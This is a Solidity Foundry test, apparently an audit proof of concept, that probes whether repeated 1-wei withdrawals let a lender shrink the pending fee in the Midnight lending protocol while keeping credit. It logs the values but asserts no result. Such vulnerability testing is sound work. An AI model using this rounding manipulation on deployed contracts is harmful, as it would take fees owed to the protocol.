// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";

import "forge-std/console.sol";

contract FeeRoundingPOC is BaseTest {
    function test_FeeRounding() public {
        CollateralParams[] memory collaterals = new CollateralParams[](1);
        collaterals[0] = CollateralParams({
            token: address(collateralToken1),
            oracle: address(oracle1),
            lltv: LLTV_4,
            maxLif: _maxLif(LLTV_4, LIQUIDATION_CURSOR_LOW)
        });
        Market memory market = Market({
            loanToken: address(loanToken),
            collateralParams: collaterals,
            maturity: block.timestamp + 30 days,
            enterGate: address(0),
            liquidatorGate: address(0),
            rcfThreshold: 1e6
        });
        bytes32 marketId = midnight.toId(market);

        // Set fee to non-zero
        vm.startPrank(midnight.feeSetter());
        midnight.setDefaultContinuousFee(address(loanToken), uint256(1e16) / 365 days); // 1% annualized
        vm.stopPrank();

        // Let's create credit and then repeatedly withdraw tiny amounts
        // to see if we can manipulate pendingFee to 0 while keeping credit
        
        deal(address(loanToken), lender, 1000e18);
        vm.startPrank(lender);
        loanToken.approve(address(midnight), type(uint256).max);

        Offer memory offer = Offer({
            maker: lender,
            market: market,
            tick: 0,
            group: bytes32(0),
            start: uint32(block.timestamp),
            expiry: uint32(block.timestamp + 1 days),
            maxAssets: 0,
            maxUnits: type(uint256).max,
            buy: true, // buy debt -> get credit
            reduceOnly: false,
            receiverIfMakerIsSeller: lender,
            ratifier: address(dummyRatifier),
            callback: address(0),
            callbackData: ""
        });

        // Borrower takes offer
        deal(address(loanToken), borrower, 1000e18);
        deal(address(collateralToken1), borrower, 1000e18);
        vm.startPrank(borrower);
        loanToken.approve(address(midnight), type(uint256).max);
        collateralToken1.approve(address(midnight), type(uint256).max);
        midnight.supplyCollateral(market, 0, 1000e18, borrower);
        
        midnight.take(
            offer,
            "",
            100e18,
            borrower,
            borrower,
            address(0),
            ""
        );
        vm.stopPrank();

        // Borrower repays so lender can withdraw
        deal(address(loanToken), borrower, 100e18);
        vm.startPrank(borrower);
        midnight.repay(market, 100e18, borrower, address(0), "");
        vm.stopPrank();

        (uint128 credit1, uint128 pending1, ) = midnight.updatePositionView(market, marketId, lender);
        console.log("Initial Credit:", credit1);
        console.log("Initial Pending:", pending1);

        // Now lender repeatedly withdraws 1 wei
        vm.startPrank(lender);
        for(uint i=0; i<100; i++) {
            midnight.withdraw(market, 1, lender, lender);
        }
        vm.stopPrank();

        (uint128 credit2, uint128 pending2, ) = midnight.updatePositionView(market, marketId, lender);
        console.log("After 100x 1 wei withdraws:");
        console.log("Credit:", credit2);
        console.log("Pending:", pending2);
        
        uint128 expectedPending = uint128(uint256(pending1) * credit2 / credit1);
        console.log("Expected Pending:", expectedPending);
    }
}